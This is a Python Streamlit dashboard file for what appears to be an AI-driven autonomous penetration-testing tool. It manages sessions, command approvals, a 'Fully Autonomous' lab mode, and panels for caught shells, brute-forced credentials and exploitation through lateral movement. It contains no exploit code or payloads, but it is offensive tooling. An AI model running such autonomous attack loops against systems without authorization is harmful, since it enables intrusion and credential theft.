            session_name = st.text_input(
                "Session Name (Optional)",
                placeholder="Pentest-2024-Q1",
                help="Custom name for this session"
            )
        
        with col2:
            scan_type = st.selectbox(
                "Initial Scan Type",
                ["Quick", "Default", "Full", "Stealth"],
                index=1,
                help="Type of initial reconnaissance scan"
            )
        
        # Advanced options
        with st.expander("🔧 Advanced Options"):
            col1, col2 = st.columns(2)
            
            with col1:
                auto_approval = st.checkbox(
                    "Auto-run routine LOW/MEDIUM commands",
                    value=False,
                    help="Automatically execute routine reconnaissance and enumeration commands. HIGH-risk actions still wait for approval."
                )

                full_auto_checkbox = st.checkbox(
                    "⚡ Fully Autonomous (lab mode)",
                    value=False,
                    help="Never pause THIS session for manual approval, including HIGH-risk "
                         "commands (the self-critique safety check still runs and can still "
                         "block a command it cannot vet). Use only against targets you own or "
                         "are explicitly authorized to test, such as an isolated lab."
                )
                
                parallel_scans = st.checkbox(
                    "Enable parallel scanning",
                    value=False,
                    help="Scan multiple targets simultaneously (if applicable)"
                )
            
            with col2:
                evidence_collection = st.checkbox(
                    "Auto-collect evidence",
                    value=True,
                    help="Automatically collect and store evidence from successful commands"
                )
                
                detailed_logging = st.checkbox(
                    "Enable detailed logging",
                    value=False,
                    help="Record detailed logs for debugging and analysis"
                )

        st.markdown("<h3 class='sub-header'>✅ Authorization</h3>", unsafe_allow_html=True)
        authorization_confirmed = st.checkbox(
            "I confirm I own this target or have explicit written authorization to test it, "
            "and I accept responsibility for this engagement.",
            value=False,
            help="Required. KMN-CyberSeek will actively scan and may attempt exploitation against this target."
        )

        st.markdown("---")

        # Submit button
        submit_col1, submit_col2, submit_col3 = st.columns([1, 2, 1])
        with submit_col2:
            submitted = st.form_submit_button(
                "🚀 Start New Session",
                use_container_width=True,
                type="primary", disabled=not can_operate()
            )
        
        if submitted:
            if not target_ip:
                st.error("Please enter a target IP address or domain.")
                return
            if not authorization_confirmed:
                st.error("You must confirm authorization to test this target before starting a session.")
                return

            preflight = dashboard_api("POST", "/preflight", {
                "target": target_ip,
                "authorization_confirmed": authorization_confirmed,
                "full_auto": full_auto_checkbox,
            })
            if not render_checks(preflight):
                return

            # Show loading spinner
            with st.spinner("Creating new session and starting reconnaissance..."):
                result = start_session(
                    target_ip, target_domain, session_name,
                    auto_approve=auto_approval,
                    authorization_confirmed=authorization_confirmed,
                    full_auto=full_auto_checkbox
                )

                if result and result.get("error"):
                    st.error(f"Failed to create session: {result['error']}")
                elif result:
                    st.success(f"✅ Session created successfully!")
                    st.balloons()
                    
                    # Show session details
                    with st.container():
                        st.markdown("### 📋 Session Details")
                        col1, col2 = st.columns(2)
                        
                        with col1:
                            st.markdown(f"**Session ID:** `{result['session_id']}`")
                            st.markdown(f"**Target:** `{result['target']}`")
                            st.markdown(f"**Status:** `{result['status']}`")
                        
                        with col2:
                            st.markdown(f"**Message:** {result['message']}")
                            st.markdown(f"**Started:** {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")
                    
                    # Auto-select this session
                    st.session_state.selected_session = result['session_id']
                    
                    # Show next steps
                    st.markdown("### 👣 Next Steps")
                    st.markdown("""
                    1. **Monitor progress** in the Active Sessions tab
                    2. **Review AI decisions** as they come in
                    3. **Approve/deny** high-risk commands when prompted
                    4. **Execute manual commands** in the Command Console
                    """)
                    
                    # Button to go to active sessions - removed due to Streamlit form constraints
                    # Users can navigate using the sidebar menu
                    st.info("Use the sidebar menu to navigate to Active Sessions")
                else:
                    st.error("Failed to create session. Please check backend logs.")


def show_active_sessions():
    """Active sessions management page."""
    st.markdown("<h1 class='main-header'>📋 Active Sessions</h1>", unsafe_allow_html=True)
    
    if not check_backend_health():
        st.error("Backend is not available. Please start the FastAPI server.")
        return
    
    # Get sessions
    sessions = get_sessions()
    
    if not sessions:
        st.info("👈 Please click on 'New Session' in the sidebar navigation to get started.")
        return
    
    # Session selector
    session_options = {s['session_id']: f"{s['target_ip']} - {s['status']} - {s['session_id'][:8]}" 
                      for s in sessions}
    
    selected_session = st.selectbox(
        "Select Session to Manage:",
        options=list(session_options.keys()),
        format_func=lambda x: session_options[x],
        index=0 if sessions else None
    )
    
    if selected_session:
        st.session_state.selected_session = selected_session
        session_details = get_session_details(selected_session)
        
        if session_details:
            display_session_details(session_details)
        else:
            st.error("Failed to load session details.")
    else:
        st.info("Select a session to view details.")


def display_session_details(session_details: Dict):
    """Display detailed information about a session."""
    # Session header
    col1, col2 = st.columns([2, 1])

    with col1:
        st.markdown(f"### Session: `{session_details['session_id']}`")
        st.markdown(f"**Target:** `{session_details['target_ip']}`")
        if session_details.get('target_domain'):
            st.markdown(f"**Domain:** `{session_details['target_domain']}`")
        st.markdown(f"**Created:** {session_details.get('created_at', 'N/A')}")

    with col2:
        status = session_details.get('status', 'unknown')
        status_class = f"status-{status}"
        st.markdown(f"**Status:** <span class='status-badge {status_class}'>{status.upper()}</span>", unsafe_allow_html=True)
        stage_display = session_details.get('current_stage', 'N/A').replace('_', ' ').title()
        st.markdown(f"**Stage:** {stage_display}")
        _auto_on = st.session_state.get("pref_auto_refresh", True)
        _rc1, _rc2 = st.columns([1, 1])
        with _rc1:
            if st.button("🔄 Refresh", key=f"manual_refresh_{session_details.get('session_id','')}",
                         use_container_width=True):
                st.rerun()
        with _rc2:
            st.caption("🟢 live" if _auto_on else "⏸ manual")

    st.markdown("---")
    safe_report = dashboard_api("GET", session_path(session_details["session_id"]) + "/report.json")
    render_report_status(safe_report)
    if not can_read_sensitive():
        show_safe_report(session_details["session_id"])
        show_finding_lifecycle(session_details["session_id"], safe_report)
        st.info("This identity has safe-report access only. Sensitive session panels are unavailable.")
        return
    
    # Session tabs — show pending command count on Commands tab so operator
    # knows when manual approval is needed without opening the tab first.
    pending_count = len(session_details.get("pending_commands", []))
    cmd_tab_label = f"⚡ Commands ({pending_count} pending)" if pending_count > 0 else "⚡ Commands"

    _shell_count = len(get_shell_sessions(session_details.get("session_id", "")))
    _shell_label = f"🐚 Shells ({_shell_count})" if _shell_count else "🐚 Shells"

    tab1, tab2, tab3, tab4, tab5, tab6, tab7, tab8, tab9, tab10, tab11 = st.tabs(
        ["📊 Overview", "🔍 Scan Results", "🛡️ Vulnerabilities", "🤖 AI Decisions",
         cmd_tab_label, "📁 Evidence", "🔑 Credentials", _shell_label, "API Coverage", "Operations", "Sources / Handoffs"]
    )

    with tab1:
        show_session_overview(session_details)

    with tab2:
        show_scan_results(session_details)

    with tab3:
        show_finding_lifecycle(session_details["session_id"], safe_report)

    with tab4:
        show_ai_decisions(session_details)

    with tab5:
        show_commands(session_details)

    with tab6:
        show_evidence(session_details)

    with tab7:
        show_credentials(session_details)

    with tab8:
        if can_operate():
            show_shells(session_details)
        else:
            st.info("Shell execution requires an operator role.")

    with tab9:
        show_assessment(session_details["session_id"])

    with tab10:
        show_operations(session_details["session_id"])

    with tab11:
        show_sources_and_handoffs(session_details["session_id"], safe_report)

    # Floating 💬 AI chat bubble — visible from any tab of this session.
    render_floating_chat(session_details)

    # ── Live auto-refresh ─────────────────────────────────────────────────────
    # The AI loop runs autonomously in the backend; without this the Overview
    # would freeze on whatever snapshot was first loaded (e.g. "Scanning") and
    # never reflect progress. While the session is actively working, re-run the
    # page on an interval so hosts/services/commands/decisions update live.
    _st_status = (session_details.get("status") or "").lower()
    _auto = st.session_state.get("pref_auto_refresh", True)
    if _auto and _st_status in ("scanning", "analyzing", "executing", "ready"):
        _interval = max(4, int(st.session_state.get("pref_refresh_interval", 5)))
        time.sleep(_interval)
        st.rerun()


def _render_chat_history(session_details: Dict):
    """Render the persisted chat transcript messenger-style (scroll up to review)."""
    history = session_details.get("chat_history", []) or []
    if not history:
        st.caption("No messages yet — ask the AI about this session below.")
        return
    for m in history[-60:]:
        text = html.escape(str(m.get("text", "")))
        ts = (m.get("timestamp") or "")[11:16]
        if m.get("role") == "user":
            st.markdown(
                f"<div style='text-align:right;margin:4px 0'>"
                f"<span style='background:#2b5278;color:#fff;padding:6px 11px;"
                f"border-radius:14px 14px 2px 14px;display:inline-block;max-width:88%;"
                f"text-align:left'>{text}</span>"
                f"<div style='font-size:0.65rem;color:#888'>{ts}</div></div>",
                unsafe_allow_html=True,
            )
        else:
            st.markdown(
                f"<div style='text-align:left;margin:4px 0'>"
                f"<span style='background:#33383f;color:#e8e8e8;padding:6px 11px;"
                f"border-radius:14px 14px 14px 2px;display:inline-block;max-width:88%'>"
                f"{text}</span>"
                f"<div style='font-size:0.65rem;color:#888'>🤖 {ts}</div></div>",
                unsafe_allow_html=True,
            )


def _render_steer_ask_widgets(session_id: str, session_details: Dict):
    """The Steer + Ask controls, shared between the floating chat popover and the
    inline fallback (older Streamlit without st.popover)."""
    status = (session_details.get("status") or "").lower()
    is_active = status in ("scanning", "analyzing", "executing", "ready")

    # ── Steer — ONLY for a live/active session (keeps the chat clean) ──
    if is_active and can_operate():
        active_instr = session_details.get("operator_instructions", [])
        if active_instr:
            st.caption("AI is following: " + " · ".join(f"`{i}`" for i in active_instr[-4:]))
        with st.form(f"steer_form_{session_id}", clear_on_submit=True):
            steer_txt = st.text_input(
                "🎯 Steer — applies on the AI's next decision",
                key=f"steer_input_{session_id}",
                placeholder="Focus on GlassFish 4848; skip SMB; try Ghostcat on 8009",
            )
            if st.form_submit_button("Send instruction", use_container_width=True):
                if steer_txt.strip():
                    res = steer_session(session_id, steer_txt.strip())
                    if res.get("status") == "success":
                        st.success("Sent — the AI follows it on its next step.")
                        time.sleep(0.3)
                        st.rerun()
                    else:
                        st.error(res.get("message", "Failed to send."))
                else:
                    st.warning("Type an instruction first.")
    else:
        st.caption("🎯 Steering is available only while the session is running (active).")

    st.markdown("---")

    # ── Chat — persisted transcript + Enter-to-send question box ──
    st.markdown("**💬 Chat about this session**")
    _render_chat_history(session_details)
    with st.form(f"ask_form_{session_id}", clear_on_submit=True):
        ask_txt = st.text_input(
            "Message", key=f"ask_input_{session_id}",
            placeholder="What have you found? What's blocking you? What next?",
            label_visibility="collapsed",
        )
        if st.form_submit_button("Send", use_container_width=True):
            if ask_txt.strip():
                with st.spinner("Asking the AI..."):
                    ask_session(session_id, ask_txt.strip())
                st.rerun()  # re-fetch shows the new Q + A from the saved transcript
            else:
                st.warning("Type a message first.")


def render_floating_chat(session_details: Dict):
    """Facebook-style floating chat bubble (bottom-right) for steering / asking the
    AI while any tab of the session is open. Uses st.popover (Streamlit ≥1.31);
    on older versions the inline panel in the Overview tab is used instead."""
    session_id = session_details.get("session_id")
    if not session_id or not hasattr(st, "popover"):
        return

    # Pin the popover trigger to the bottom-right and style it like a messenger bubble.
    st.markdown(
        """
        <style>
        div[data-testid="stPopover"] {
            position: fixed !important;
            bottom: 24px; right: 24px;
            z-index: 1000; width: auto !important;
        }
        div[data-testid="stPopover"] button {
            border-radius: 24px !important;
            padding: 10px 20px !important;
            font-weight: 600 !important;
            color: #fff !important;
            background: linear-gradient(135deg, #d32f2f, #b43a2f) !important;
            border: none !important;
            box-shadow: 0 4px 16px rgba(0,0,0,0.45) !important;
        }
        </style>
        """,
        unsafe_allow_html=True,
    )

    active_instr = session_details.get("operator_instructions", [])
    label = "💬 AI Chat" + (f" · {len(active_instr)}" if active_instr else "")
    with st.popover(label, use_container_width=False):
        st.markdown(f"### 🧭 Steer & Ask")
        st.caption(f"Session `{session_id}` · {session_details.get('status','?')}")
        _render_steer_ask_widgets(session_id, session_details)


def show_session_overview(session_details: Dict):
    """Show session overview."""
    session_id = session_details.get("session_id")
    
    # Statistics grid
    col1, col2, col3, col4 = st.columns(4)

    with col1:
        st.metric("Hosts Found", session_details.get('discovered_hosts_count', 0))

    with col2:
        st.metric("Services Found", session_details.get('discovered_services_count', 0))

    with col3:
        st.metric("Commands Executed", session_details.get('commands_executed_count', 0))

    with col4:
        st.metric("AI Decisions", session_details.get('ai_decisions_count', 0))

    target_os = session_details.get("target_os", "unknown")
    if target_os != "unknown":
        st.caption(
            f"Target OS: **{target_os}** | framework confidence "
            f"{float(session_details.get('target_os_confidence') or 0):.2f}"
        )

    st.markdown("---")

    # ── ACTION REQUIRED banner — shown before anything else so operator sees it immediately ──
    pending_cmds = get_pending_commands(session_id) if session_id else []
    if pending_cmds:
        st.markdown(
            "<div style='background:#7b3f00;border:2px solid #ff8c00;border-radius:8px;"
            "padding:14px 18px;margin-bottom:16px'>"
            "<span style='font-size:1.2rem;font-weight:700;color:#ffd580'>🔔 ACTION REQUIRED — Command Awaiting Approval</span>"
            "</div>",
            unsafe_allow_html=True
        )
        for _pc in pending_cmds:
            _risk = (_pc.get("risk_level") or ("high" if _pc.get("requires_approval") else "medium")).upper()
            _risk_color = "#e53935" if _risk == "HIGH" else "#fb8c00" if _risk == "MEDIUM" else "#43a047"
            st.markdown(
                f"<div style='background:#1a1a2e;border-left:4px solid {_risk_color};"
                f"padding:10px 14px;border-radius:4px;margin:6px 0;font-family:monospace'>"
                f"<span style='color:{_risk_color};font-weight:700'>[{_risk}]</span> "
                f"<span style='color:#e0e0e0'>{_pc.get('command','')}</span></div>",
                unsafe_allow_html=True
            )
            _ac, _dc = st.columns([1, 1])
            with _ac:
                if st.button(f"✅ Approve", key=f"ov_approve_{_pc['command_id']}",
                             use_container_width=True, type="primary", disabled=not can_review()):
                    approve_command(session_id, _pc["command_id"])
                    st.rerun()
            with _dc:
                if st.button(f"❌ Deny", key=f"ov_deny_{_pc['command_id']}",
                             use_container_width=True, disabled=not can_review()):
                    deny_command(session_id, _pc["command_id"])
                    st.rerun()
        st.markdown("")

    # ── AI loop / auto-pivot status ───────────────────────────────────────────
    ai_decisions = session_details.get("ai_decisions", [])
    exhausted_services = session_details.get("exhausted_services", [])
    _last_ctx = ai_decisions[-1].get("context") if ai_decisions else ""

    if _last_ctx == "pivot_limit_reached":
        st.error(
            "🛑 **Auto-pivot limit reached** — all known attack vectors have been "
            "exhausted without success. Manual review required. Use **Command Console** "
            "to try a specific technique, or **Full Rescan** to reset."
        )
    elif _last_ctx == "no_next_step":
        st.warning(
            "🤔 **AI returned no next command** — the model either considers the current "
            "stage complete or is failing to produce output. Click **Resume** to ask again, "
            "or advance manually via the **Command Console**."
        )
    elif _last_ctx == "loop_error":
        st.error(
            "⚠️ **Agentic loop error** — analysis of the last command's output failed. "
            "Auto-execution paused. Click **Resume** to retry, or run the next step manually."
        )
    elif _last_ctx == "watchdog_stalled":
        st.error(
            "🐕 **Watchdog: session was stuck** — it stopped making progress and didn't "
            "recover after automatic retries. Auto-execution paused. Click **Resume** to "
            "try again, or run the next step manually via the **Command Console**."
        )

    # Live shell caught → celebratory, actionable banner pointing at the Shells tab.
    if any(d.get("context") == "shell_caught" for d in ai_decisions):
        st.success(
            "🐚 **Live shell caught!** A session landed on the managed handler — "
            "open the **🐚 Shells** tab to control it (whoami, sysinfo, hashdump…)."
        )
    elif _last_ctx == "handler_started":
        st.info(
            "🎧 **Listener up** — a Metasploit multi/handler was auto-started for the "
            "exploitation phase. Exploits will deliver their shell here; caught sessions "
            "appear in the **🐚 Shells** tab."
        )
    elif _last_ctx == "auto_pivot":
        if exhausted_services:
            st.info(
                f"🔄 **Auto-pivoting** — exhausted: `{'`, `'.join(exhausted_services)}`. "
                "AI is selecting a new attack vector automatically."
            )
    elif _last_ctx == "loop_prevention":
        st.warning(
            "⚠️ **AI Loop Detected** — pivoting to next attack vector automatically. "
            "If the session doesn't continue within a few seconds, click **Resume**."
        )

    if exhausted_services:
        st.caption(f"🚫 Exhausted vectors (AI will skip): {', '.join(f'`{s}`' for s in exhausted_services)}")

    # ── Confirmed compromises — proof of access captured from command output ──
    compromises = session_details.get("compromise_evidence", [])
    if compromises:
        st.success(f"🎯 **{len(compromises)} confirmed compromise(s)** — access proven on the target.")
        for _c in compromises[-6:]:
            _priv = _c.get("privilege", "unknown")
            _priv_icon = "👑" if "root" in _priv.lower() or "system" in _priv.lower() or "admin" in _priv.lower() else "👤"
            with st.expander(
                f"{_priv_icon} {_c.get('service','?')}:{_c.get('port','?')} on "
                f"{_c.get('host','?')} — {_priv}",
                expanded=False,
            ):
                st.caption(f"Via: `{_c.get('command','')}`  ·  Signal: {_c.get('signal','')}")
                if _c.get("proof"):
                    st.code(_c["proof"], language="text")

    # ── Methodology coverage matrix (Coverage Engine) ─────────────────────────
    _cov = session_details.get("service_coverage", {}) or {}
    if _cov:
        _svc_cov = {k: v for k, v in _cov.items() if k != "__postex__"}
        if _svc_cov:
            _avg = round(sum(v.get("pct", 0) for v in _svc_cov.values()) / len(_svc_cov))
            with st.expander(f"🧭 Methodology Coverage — {_avg}% avg across {len(_svc_cov)} service(s)", expanded=False):
                for key, v in sorted(_svc_cov.items()):
                    pct = v.get("pct", 0)
                    state = v.get("state", "untested")
                    bar = "█" * (pct // 10) + "░" * (10 - pct // 10)
                    st.markdown(f"**`{key}`** `{bar}` {pct}% · _{state}_")
                    if v.get("pending"):
                        st.caption("pending: " + " · ".join(v["pending"][:5]))
                _px = _cov.get("__postex__")
                if _px:
                    st.markdown(f"**post-exploitation** {_px.get('pct',0)}% · _{_px.get('state','')}_")

    # ── Brute-force worker panel (decoupled) ──────────────────────────────────
    _bf = get_bruteforce_status(session_id) if session_id else []
    if _bf:
        _found = sum(j.get("creds_found", 0) for j in _bf)
        with st.expander(f"🔓 Brute-force — {len(_bf)} job(s), {_found} credential(s) found", expanded=False):
            for j in _bf:
                icon = {"queued": "⏳", "running": "🔄", "done": "✅", "error": "⚠️"}.get(j.get("status"), "•")
                st.markdown(f"{icon} `{j.get('service')}` {j.get('host')}:{j.get('port')} — "
                            f"{j.get('status')} · {j.get('creds_found', 0)} found")

    # Check if session is in analyzing state and show loading indicator
    if session_details.get("status") == "analyzing":
        st.info("⏳ **AI is analyzing vulnerabilities and formulating the attack plan...**")
        st.markdown("<br>", unsafe_allow_html=True)

    status = session_details.get("status", "").lower()

    # A recovery/pause context on the LAST decision means the loop halted and is
    # waiting for the operator — even though status is still "ready". In that case
    # Resume MUST be enabled (the banner tells the user to click it).
    _PAUSED_CTX = {
        "loop_error", "no_next_step", "watchdog_stalled",
        "pivot_limit_reached", "loop_prevention",
    }
    _is_paused = _last_ctx in _PAUSED_CTX

    # "ready" normally means the AI autonomous loop is active (commands executing
    # via auto-approve); Resume is disabled then to avoid spawning a duplicate
    # analysis task. But when the session is paused (above), treat it as resumable.
    in_progress = status in ("scanning", "analyzing", "executing", "ready") and not _is_paused
    has_data = (
        session_details.get("discovered_hosts_count", 0) > 0
        or session_details.get("commands_executed_count", 0) > 0
    )

    # Detect "ghost running": status=failed but commands are still being logged.
    # This happens when asyncio tasks queued before the failure keep executing.
    # Show an informational banner so the user knows the backend will drain soon.
    if status == "failed":
        cmd_count = session_details.get("commands_executed_count", 0)
        ai_count  = session_details.get("ai_decisions_count", len(session_details.get("ai_decisions", [])))
        if cmd_count > 0 or ai_count > 0:
            st.warning(
                "⚠️ **Session marked failed** — queued tasks may still be finishing in the background. "
                "Wait a few seconds, then refresh. If the problem persists, use **Reset AI** to restart analysis "
                "from the existing scan data, or **Full Rescan** to start from scratch.",
                icon=None
            )

    # ── Status indicator + live output ────────────────────────────────────────
    if in_progress:
        if status == "ready":
            st.button("🟢 Session Active — AI is running autonomously",
                      disabled=True, use_container_width=True)
        else:
            st.button(f"⏳ {status.title()} in progress...", disabled=True, use_container_width=True)
        if status == "executing":
            try:
                live_resp = api_session.get(f"{API_BASE}/sessions/{session_id}/live_output", timeout=3)
                if live_resp.status_code == 200:
                    live_data = live_resp.json()
                    if live_data.get("is_live") and live_data.get("live_output"):
                        st.markdown("##### 📡 Live Output (streaming)")
                        st.code(live_data["live_output"], language="text")
            except Exception:
                pass

    # ── Fully Autonomous toggle — per-session, lab-only ────────────────────────
    _full_auto_on = bool(session_details.get("full_auto", False))
    _full_auto_active = bool(session_details.get("full_auto_active", _full_auto_on))
    _full_auto_requested = bool(session_details.get("full_auto_requested", _full_auto_on))
    _full_auto_eligible = bool(session_details.get("full_auto_eligible", True))
    _full_auto_global = bool(session_details.get("full_auto_global", False))
    _full_auto_reason = session_details.get("full_auto_block_reason")
    fa_col1, fa_col2 = st.columns([3, 1])
    with fa_col1:
        if _full_auto_active:
            st.success(
                "⚡ **Fully Autonomous** is ON — commands execute without approval "
                "prompts (HIGH-risk still passes the self-critique safety check). "
                "Use only for authorized lab targets."
            )
        elif _full_auto_requested:
            st.warning(
                "Fully Autonomous was requested but is blocked by the execution policy: "
                f"{_full_auto_reason or 'operator review is required'}"
            )
        else:
            st.caption(
                "⚡ Fully Autonomous is OFF — HIGH-risk and policy-blocked commands "
                "wait for your approval."
            )
            if _full_auto_reason:
                st.caption(f"Full-auto eligibility: {_full_auto_reason}")
    with fa_col2:
        _fa_label = "Turn Off" if _full_auto_on else "Turn On"
        if st.button(f"⚡ {_fa_label}", key=f"toggle_full_auto_{session_id}",
                     help=("Disable global FULL_AUTO_MODE in Settings to change this session's override."
                           if _full_auto_global else _full_auto_reason),
                     use_container_width=True,
                     disabled=(not can_operate() or _full_auto_global
                               or (not _full_auto_eligible and not _full_auto_on))):
            if set_session_full_auto(session_id, not _full_auto_on):
                time.sleep(0.3)
                st.rerun()
            else:
                st.error("Failed to update Fully Autonomous mode.")

    # ── Session control buttons — all four always visible ─────────────────────
    # Resume/Start: shown always, disabled while in_progress (prevents duplicate
    # AI loop spawning but stays visible so the user knows it exists).
    # Reset AI, Delete, Full Rescan: always clickable regardless of status.
    st.markdown("")
    btn_col1, btn_col2, btn_col3 = st.columns(3)

    with btn_col1:
        if status == "initialized" and not has_data:
            # Fresh session — show Start (clickable only when not in_progress)
            st.button("🚀 Start",
                      help="Run initial nmap scan and begin AI analysis",
                      type="primary" if not in_progress else "secondary",
                       disabled=in_progress or not can_operate(),
                      use_container_width=True,
                      on_click=lambda: api_session.post(f"{API_BASE}/sessions/{session_id}/start") or time.sleep(0.3))
        else:
            # Existing data — Resume (disabled while running to prevent duplicate loop)
            if st.button("▶️ Resume",
                         help="Continue AI analysis from current scan data (no re-scan). Disabled while session is already running.",
                         type="primary" if not in_progress else "secondary",
                          disabled=in_progress or not can_operate(),
                         use_container_width=True):
                api_session.post(f"{API_BASE}/sessions/{session_id}/resume")
                time.sleep(0.5)
                st.rerun()

    with btn_col2:
        _reset_primary = in_progress and status == "failed"
        if st.button("🔄 Reset AI",
                     help="Keep scan data — clear AI decisions/commands and re-analyze. "
                          "Safe to use while session is running (stops the current loop).",
                      type="primary" if _reset_primary else "secondary",
                      use_container_width=True, disabled=not can_operate()):
            api_session.post(f"{API_BASE}/sessions/{session_id}/restart")
            time.sleep(0.5)
            st.rerun()

    with btn_col3:
        if st.button("🗑️ Delete",
                      help="Permanently delete this session and all its data",
                      use_container_width=True, disabled=not ui_allows("DELETE", "/api" + session_path(session_id))):
            response = api_session.delete(f"{API_BASE}/sessions/{session_id}")
            if response.status_code == 200:
                st.session_state.selected_session = None
                time.sleep(0.5)
                st.rerun()
            else:
                st.error(f"Failed to delete session: {response.status_code}")

    # Stop Engagement — an actual hard stop, not a suggestion. Steering
    # instructions ("end now", "skip remaining steps") are advisory: they get
    # injected into the AI's next prompt as high-priority guidance, but the
    # loop only stops once the AI itself decides to comply, which can take
    # many more turns (or never, for a stubborn model). This button cancels
    # pending commands and the in-flight AI task immediately, regardless of
    # what the AI is doing.
    if status in ("executing", "analyzing", "ready"):
        if st.button("🛑 Stop Engagement",
                     help="Immediately halt this session — cancels any pending/queued command "
                          "and the running AI loop right now. Unlike a Steer instruction, this "
                          "does not wait for the AI to agree to stop.",
                      use_container_width=True, disabled=not can_operate()):
            result = cancel_session(session_id)
            if result.get("status") == "error":
                st.error(f"Failed to stop session: {result.get('message', 'unknown error')}")
            else:
                st.success("Engagement stopped.")
                time.sleep(0.5)
                st.rerun()

    # Full rescan — separate row, less prominent (expensive operation)
    if has_data:
        if st.button("🔁 Full Rescan",
                     help="Days have passed and port state may have changed? "
                           "Clears ALL data (scan + AI) and re-runs nmap from scratch.",
                      use_container_width=True, disabled=not can_operate()):
            api_session.post(f"{API_BASE}/sessions/{session_id}/rescan")
            time.sleep(0.5)
            st.rerun()

    # Report download — Markdown (no deps, always works) + DOCX.
    # NOTE: a download must survive the rerun a click triggers. The old code put
    # st.download_button INSIDE `if st.button(...)`, so the save button vanished on
    # the next rerun and the download never fired ("can't export"). Fix: fetch on
    # click, stash the bytes in session_state, and render a persistent download
    # button from that state so it stays available across reruns.
    show_safe_report(session_id)
    legacy_ack = sensitive_export_ack(session_id)
    rep_col1, rep_col2 = st.columns(2)
    _md_key = f"_report_md_{session_id}"
    _docx_key = f"_report_docx_{session_id}"
    with rep_col1:
        if st.button("📝 Generate Markdown Report", use_container_width=True, disabled=not legacy_ack) and legacy_ack:
            with st.spinner("Generating report…"):
                try:
                    resp = api_session.get(f"{API_BASE}/sessions/{session_id}/report/md", timeout=120)
                    if resp.status_code == 200:
                        st.session_state[_md_key] = resp.content
                    else:
                        st.session_state.pop(_md_key, None)
                        st.error(f"Report failed ({resp.status_code}): {resp.text[:300]}")
                except Exception as e:
                    st.session_state.pop(_md_key, None)
                    st.error(f"Could not reach backend: {e}")
        if legacy_ack and st.session_state.get(_md_key):
            st.download_button(
                label="💾 Save Markdown (.md)",
                data=st.session_state[_md_key],
                file_name=f"kmn_report_{session_id[:12]}.md",
                mime="text/markdown",
                use_container_width=True,
                key=f"dl_md_{session_id}",
            )
    with rep_col2:
        if st.button("📄 Generate DOCX Report", use_container_width=True, disabled=not legacy_ack) and legacy_ack:
            with st.spinner("Generating report…"):
                try:
                    resp = api_session.get(f"{API_BASE}/sessions/{session_id}/report", timeout=120)
                    if resp.status_code == 200:
                        st.session_state[_docx_key] = resp.content
                    else:
                        st.session_state.pop(_docx_key, None)
                        st.error(f"DOCX needs python-docx ({resp.status_code}). Use Markdown instead.")
                except Exception as e:
                    st.session_state.pop(_docx_key, None)
                    st.error(f"Could not reach backend: {e}")
        if legacy_ack and st.session_state.get(_docx_key):
            st.download_button(
                label="💾 Save DOCX",
                data=st.session_state[_docx_key],
                file_name=f"kmn_report_{session_id[:12]}.docx",
                mime="application/vnd.openxmlformats-officedocument.wordprocessingml.document",
                use_container_width=True,
                key=f"dl_docx_{session_id}",
            )

    # Portable retention bundle: session snapshot + durable event/job timeline.
    _archive_key = f"_session_archive_{session_id}"
    if st.button("📦 Generate Session Archive", use_container_width=True, disabled=not legacy_ack) and legacy_ack:
        with st.spinner("Building session archive…"):
            try:
                resp = api_session.get(
                    f"{API_BASE}/sessions/{session_id}/archive", timeout=120
                )
                if resp.status_code == 200:
                    st.session_state[_archive_key] = resp.content
                else:
                    st.session_state.pop(_archive_key, None)
                    st.error(f"Archive failed ({resp.status_code}): {resp.text[:300]}")
            except Exception as e:
                st.session_state.pop(_archive_key, None)
                st.error(f"Could not reach backend: {e}")
    if legacy_ack and st.session_state.get(_archive_key):
        st.download_button(
            label="💾 Save Session Archive (.zip)",
            data=st.session_state[_archive_key],
            file_name=f"kmn_archive_{session_id[:12]}.zip",
            mime="application/zip",
            use_container_width=True,
            key=f"dl_archive_{session_id}",
        )

    # ── Steer / Ask the AI ────────────────────────────────────────────────────
    # Modern Streamlit shows the floating 💬 chat bubble (bottom-right, rendered in
    # display_session_details). Only fall back to an inline panel when st.popover
    # isn't available.
    if not hasattr(st, "popover"):
        st.markdown("### 🧭 Steer & Ask")
        _render_steer_ask_widgets(session_id, session_details)
        st.markdown("---")

    # Session timeline - dynamically determined based on current_stage
    st.markdown("### 📅 Session Timeline")

    # Get current stage from session details
    current_stage = session_details.get('current_stage', '').lower()
    
    # Define the typical flow of stages - must match AI's attack_phase outputs exactly
    stages = [
        {"event": "Session created",       "stage_key": "created"},
        {"event": "OSINT",                 "stage_key": "osint"},
        {"event": "Reconnaissance",        "stage_key": "reconnaissance"},
        {"event": "Enumeration",           "stage_key": "enumeration"},
        {"event": "Vulnerability Analysis","stage_key": "vulnerability_analysis"},
        {"event": "Exploitation",          "stage_key": "exploitation"},
        {"event": "Post-Exploitation",     "stage_key": "post_exploitation"},
        {"event": "Privilege Escalation",  "stage_key": "privilege_escalation"},
        {"event": "Lateral Movement",      "stage_key": "lateral_movement"},
        {"event": "Credential Reuse",      "stage_key": "credential_reuse"},
    ]
    
    # Build a set of stages that the AI actually worked on — a stage is "done"
    # only if at least one AI decision has that attack_phase, AND it comes before
    # the current stage.  Prevents the timeline from showing Done for stages that
    # were skipped by a bad AI attack_phase jump.
    ai_decisions = session_details.get("ai_decisions", [])
    worked_stages = {d.get("attack_phase", "").lower() for d in ai_decisions if d.get("attack_phase")}

    # Find current stage index
    current_stage_index = None
    for i, stage in enumerate(stages):
        if current_stage == stage["stage_key"]:
            current_stage_index = i
            break

    timeline_data = []
    for i, stage in enumerate(stages):
        if i == 0:
            # "Session created" is always done
            status = "completed"
        elif current_stage_index is None:
            status = "in_progress" if (i == 1 and session_details.get('discovered_hosts_count', 0) > 0) else "pending"
        elif i < current_stage_index:
            # Only mark as completed if the AI actually ran decisions in this stage.
            # Stages that were "passed through" without any decisions show as skipped.
            status = "completed" if stage["stage_key"] in worked_stages else "skipped"
        elif i == current_stage_index:
            status = "in_progress"
        else:
            status = "pending"

        if i == 0:
            time_label = session_details.get('created_at', 'N/A')
        elif status == "completed":
            time_label = "Done"
        elif status == "skipped":
            time_label = "—"
        elif status == "in_progress":
            time_label = "Now"
        else:
            time_label = "Next"

        timeline_data.append({"time": time_label, "event": stage["event"], "status": status})

    for item in timeline_data:
        if item["status"] == "completed":
            icon = "✅"
        elif item["status"] == "in_progress":
            icon = "🔄"
        elif item["status"] == "skipped":
            icon = "⚡"   # skipped/fast-forwarded by AI
        else:
            icon = "⏳"
        st.markdown(f"{icon} **{item['time']}** - {item['event']}")

    # ── Strategic Layer Panel ──────────────────────────────────────────────────
